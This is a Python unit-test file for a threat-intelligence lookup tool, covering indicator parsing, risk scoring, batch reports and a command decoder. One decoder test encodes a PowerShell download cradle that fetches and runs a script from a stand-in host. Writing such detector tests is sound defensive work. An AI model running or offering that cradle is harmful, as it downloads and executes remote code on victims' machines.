"""Offline unit tests for IOC Phantom core helpers (no network)."""

from __future__ import annotations

import unittest

import ioc_hunter_ai_combined as m


class ClassifyInputTests(unittest.TestCase):
    def test_ipv4_and_defanged(self):
        self.assertEqual(m.classify_input("8.8.8.8"), ("ip", "8.8.8.8"))
        self.assertEqual(m.classify_input("1.2.3[.]4"), ("ip", "1.2.3.4"))
        self.assertEqual(m.classify_input("8.8.8.8:53"), ("ip", "8.8.8.8"))

    def test_private_ip_rejected(self):
        kind, err = m.classify_input("10.0.0.1")
        self.assertIsNone(kind)
        self.assertIn("not a public IP", err)

    def test_ipv6(self):
        kind, value = m.classify_input("2001:4860:4860::8888")
        self.assertEqual(kind, "ip")
        self.assertEqual(value, "2001:4860:4860::8888")
        kind, err = m.classify_input("::1")
        self.assertIsNone(kind)
        self.assertIn("not a public IP", err)

    def test_domain_and_port(self):
        self.assertEqual(m.classify_input("evil[.]com"), ("domain", "evil.com"))
        self.assertEqual(m.classify_input("google.com:443"), ("domain", "google.com"))

    def test_url_refang(self):
        self.assertEqual(
            m.classify_input("hxxp://evil[.]com/path"),
            ("url", "http://evil.com/path"),
        )

    def test_hash_prefixes(self):
        md5 = "a" * 32
        self.assertEqual(m.classify_input(f"md5:{md5}"), ("hash", md5))


class RiskCardTests(unittest.TestCase):
    def test_empty_unknown(self):
        card = m.risk_card([], "hash")
        self.assertEqual(card["band"], "UNKNOWN")
        self.assertIsNone(card["score"])

    def test_clean_ip_context_unknown(self):
        card = m.risk_card(
            [
                {"source": "AbuseIPDB", "found": False, "abuse_score": 0, "ok": True, "lines": []},
                {"source": "IPinfo", "found": True, "asn": "AS15169", "ok": True, "lines": []},
                {"source": "VirusTotal", "found": False, "engines": 90, "malicious": 0, "suspicious": 0, "ok": True},
            ],
            "ip",
        )
        self.assertEqual(card["band"], "UNKNOWN")
        self.assertIsNone(card["score"])

    def test_vt_hits_high(self):
        card = m.risk_card(
            [{
                "source": "VirusTotal",
                "found": True,
                "engines": 70,
                "malicious": 12,
                "suspicious": 0,
                "label": "emotet",
                "categories": ["trojan"],
            }],
            "hash",
        )
        self.assertEqual(card["band"], "HIGH")
        self.assertEqual(card["family"], "emotet")
        self.assertGreaterEqual(card["score"], 70)

    def test_domain_vt_uses_hash_tiers(self):
        # 1 engine on domain should be 20 (hash tier), not 30 (ip tier)
        card = m.risk_card(
            [{"source": "VirusTotal", "found": True, "engines": 70, "malicious": 1, "suspicious": 0}],
            "domain",
        )
        self.assertEqual(card["score"], 20)
        self.assertEqual(card["band"], "LOW")

    def test_urlhaus_signal(self):
        card = m.risk_card(
            [{
                "source": "URLhaus",
                "found": True,
                "signals": [(80, "URLhaus: malware URL (online)")],
                "family": "emotet",
            }],
            "url",
        )
        self.assertEqual(card["band"], "HIGH")
        self.assertEqual(card["score"], 80)


class PublicIpTests(unittest.TestCase):
    def test_ipv4_port(self):
        self.assertTrue(m.is_public_ip("8.8.8.8:53"))
        self.assertFalse(m.is_public_ip("192.168.1.1:80"))

    def test_ipv6(self):
        self.assertTrue(m.is_public_ip("2001:4860:4860::8888"))
        self.assertFalse(m.is_public_ip("::1"))


class VtPointsTests(unittest.TestCase):
    def test_tiers(self):
        self.assertEqual(m._vt_points(1, 0, "hash"), 20)
        self.assertEqual(m._vt_points(1, 0, "domain"), 20)
        self.assertEqual(m._vt_points(1, 0, "ip"), 30)
        self.assertEqual(m._vt_points(0, 0, "ip"), 0)


class WantsGuiAndCliBatch(unittest.TestCase):
    def test_wants_gui(self):
        self.assertTrue(m.wants_gui(["prog"]))
        self.assertFalse(m.wants_gui(["prog", "8.8.8.8"]))
        self.assertFalse(m.wants_gui(["prog", "--cli"]))


if __name__ == "__main__":
    unittest.main()


class MergeConfigTests(unittest.TestCase):
    def test_local_overrides_pcloud(self):
        from ioc_phantom.config_merge import merge_configs
        base = {"vt": "v" * 64, "groq": "", "path": "pCloud", "disabled_sources": []}
        for k in ("ha", "bazaar", "abuseipdb", "otx", "greynoise", "shodan", "urlscan",
                  "pulsedive", "ipinfo", "nvidia", "nvidia_summary", "nvidia_upgrade", "nvidia_gemma",
                  "nvidia_model", "nvidia_summary_model", "nvidia_upgrade_model", "nvidia_gemma_model", "groq_model"):
            base.setdefault(k, "")
        overlay = {"groq_api_key": "g" * 40, "disabled_sources": ["Pulsedive"]}
        merged, overridden = merge_configs(base, overlay)
        self.assertEqual(merged["groq"], "g" * 40)
        self.assertEqual(merged["vt"], "v" * 64)
        self.assertIn("Pulsedive", merged["disabled_sources"])
        self.assertIn("groq", overridden)


class SourceToggleTests(unittest.TestCase):
    def test_disabled(self):
        self.assertFalse(m.source_enabled({"disabled_sources": ["Shodan"]}, "Shodan"))
        self.assertTrue(m.source_enabled({"disabled_sources": ["Shodan"]}, "VirusTotal"))
        self.assertFalse(m.source_enabled({"disabled_sources": ["URLhaus"]}, "URLhaus (payload)"))


class ClientBriefTests(unittest.TestCase):
    def test_brief_contains_score(self):
        brief = m.client_brief({
            "indicator": "8.8.8.8",
            "label": "IPv4",
            "kind": "ip",
            "score": None,
            "band": "UNKNOWN",
            "family": "",
            "reasons": [],
            "results": [],
            "action": "## Recommended action\n\nCheck logs.",
        })
        self.assertIn("8.8.8.8", brief)
        self.assertIn("UNKNOWN", brief)


class CmdDecoderTests(unittest.TestCase):
    def test_powershell_enc_download_cradle(self):
        import base64
        from ioc_phantom.cmd_decoder import analyze_command

        cmd = 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")'
        blob = base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")
        result = analyze_command(f"powershell.exe -nop -w hidden -enc {blob}")
        self.assertEqual(result.decoded, cmd)
        self.assertEqual(result.band, "HIGH")
        self.assertGreaterEqual(result.score, 75)
        self.assertIn("download_cradle", result.tags)
        self.assertTrue(result.explanation)

    def test_benign_whoami_low(self):
        from ioc_phantom.cmd_decoder import analyze_command

        result = analyze_command("whoami")
        self.assertEqual(result.band, "LOW")
        self.assertLess(result.score, 35)

    def test_offline_without_llm(self):
        from ioc_phantom.cmd_decoder import analyze_command

        result = analyze_command("cmd /c echo hi")
        self.assertEqual(result.source, "offline")


class ParseIocRowTests(unittest.TestCase):
    def test_defanged_ip_and_domain(self):
        from ioc_phantom.iocs import parse_ioc_row

        self.assertEqual(parse_ioc_row("ip      1[.]2[.]3[.]4  (VirusTotal, OTX)"), ("ip", "1.2.3.4"))
        self.assertEqual(parse_ioc_row("domain  evil[.]com  (ThreatFox)"), ("domain", "evil.com"))

    def test_skip_file_and_header(self):
        from ioc_phantom.iocs import parse_ioc_row

        self.assertIsNone(parse_ioc_row("IOCs (defanged):"))
        self.assertIsNone(parse_ioc_row("file    C:\\Windows\\Temp\\a.exe  (VT)"))


class BatchParseTests(unittest.TestCase):
    def test_mixed_lines_dedupe_and_skip(self):
        from ioc_phantom.batch import parse_batch_text

        parsed = parse_batch_text(
            "\n".join([
                "# ticket 12",
                "8.8.8.8",
                "1.2.3[.]4",
                "evil[.]com",
                "not an ioc",
                "8.8.8.8",
                "!9.9.9.9",
            ])
        )
        values = [(i["kind"], i["value"], i["fresh"]) for i in parsed["items"]]
        self.assertEqual(values[0], ("ip", "8.8.8.8", False))
        self.assertEqual(values[1], ("ip", "1.2.3.4", False))
        self.assertEqual(values[2], ("domain", "evil.com", False))
        self.assertEqual(values[3], ("ip", "9.9.9.9", True))
        self.assertEqual(len(parsed["items"]), 4)
        self.assertEqual(len(parsed["skipped"]), 1)

    def test_cap(self):
        from ioc_phantom.batch import parse_batch_text

        parsed = parse_batch_text("\n".join(["8.8.8.8", "1.1.1.1", "9.9.9.9"]), cap=2)
        self.assertEqual(len(parsed["items"]), 2)
        self.assertEqual(parsed["truncated"], 1)
        private = parse_batch_text("10.0.0.1\n192.168.1.1")
        self.assertEqual(private["items"], [])
        self.assertEqual(len(private["skipped"]), 2)

    def test_csv_and_markdown(self):
        from ioc_phantom.batch import format_batch_csv, format_batch_markdown, row_from_result

        row = row_from_result({
            "indicator": "evil.com", "kind": "domain", "score": 80, "band": "HIGH",
            "family": "emotet", "report_path": "reports/x.md",
            "summary": "## Summary\n\nSeen on malware feeds.",
            "action": "## Recommended action\n\nBlock the domain.",
            "results": [
                {"source": "VirusTotal", "found": True, "engines": 70, "malicious": 12},
                {"source": "AbuseIPDB", "found": True, "abuse_score": 44},
            ],
        })
        csv_text = format_batch_csv([row])
        self.assertIn("evil.com", csv_text)
        self.assertIn("HIGH", csv_text)
        self.assertIn("VirusTotal: 12/70", csv_text)
        self.assertIn("AbuseIPDB: 44/100", csv_text)
        self.assertNotIn(",vt,", csv_text.splitlines()[0])
        self.assertNotIn("abuseipdb", csv_text.splitlines()[0])
        self.assertIn("Seen on malware feeds.", csv_text)
        md = format_batch_markdown([row], [{"line": "nope", "error": "invalid"}])
        self.assertIn("| evil.com |", md)
        self.assertIn("Seen on malware feeds.", md)
        self.assertIn("`nope`", md)

    def test_cli_file_expand(self):
        import tempfile
        from pathlib import Path
        from ioc_phantom.batch import expand_cli_args

        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "iocs.txt"
            path.write_text("8.8.8.8\n# skip\nevil.com\n", encoding="utf-8")
            lines, notes = expand_cli_args(["--cli", str(path)])
            self.assertEqual(lines, ["8.8.8.8", "evil.com"])
            self.assertTrue(any("loaded" in n for n in notes))
            lines2, _ = expand_cli_args(["--file", str(path), "1.1.1.1"])
            self.assertEqual(lines2, ["8.8.8.8", "evil.com", "1.1.1.1"])


class AbuseIpdbCopyTests(unittest.TestCase):
    def test_copy_keeps_original_field_table_only(self):
        try:
            from gui import copy_snippet
        except Exception as exc:  # pragma: no cover - GUI deps missing
            self.skipTest(f"gui import failed: {exc}")

        result = {
            "source": "AbuseIPDB",
            "found": True,
            "lines": [
                "confidence: 80/100",
                "reports: 12",
                "country: IL",
                "isp: Example ISP",
                "usage: Data Center/Web Hosting/Transit",
                "domain: example.net",
                "recent reports (up to 2):",
                "  2026-12-01T10:11:12+00:00 | cats [18] | scanning",
                "  2026-12-02T08:00:00+00:00 | cats [14] | brute force",
            ],
        }
        text = copy_snippet(result, "81.199.248.35")
        self.assertEqual(
            text,
            "\n".join(
                [
                    "| Field | Value |",
                    "|---|---|",
                    "| IP Address | 81.199.248.35 |",
                    "| Abuse Confidence | 80/100 |",
                    "| Total Reports | 12 |",
                    "| Country | IL |",
                    "| ISP | Example ISP |",
                    "| Usage Type | Data Center/Web Hosting/Transit |",
                    "| Domain | example.net |",
                ]
            ),
        )
        self.assertNotIn("Recent Reports", text)
        self.assertNotIn("recent reports", text.lower())
        self.assertNotIn("2026-12-01", text)
        self.assertNotIn("scanning", text)

    def test_virustotal_copy_is_unchanged(self):
        try:
            from gui import copy_snippet
        except Exception as exc:  # pragma: no cover - GUI deps missing
            self.skipTest(f"gui import failed: {exc}")

        self.assertEqual(
            copy_snippet({"source": "VirusTotal", "found": True, "engines": 70, "malicious": 12}),
            "VT Score: 12/70",
        )
        self.assertEqual(
            copy_snippet({"source": "VirusTotal", "found": False}),
            "VT Score: not found",
        )
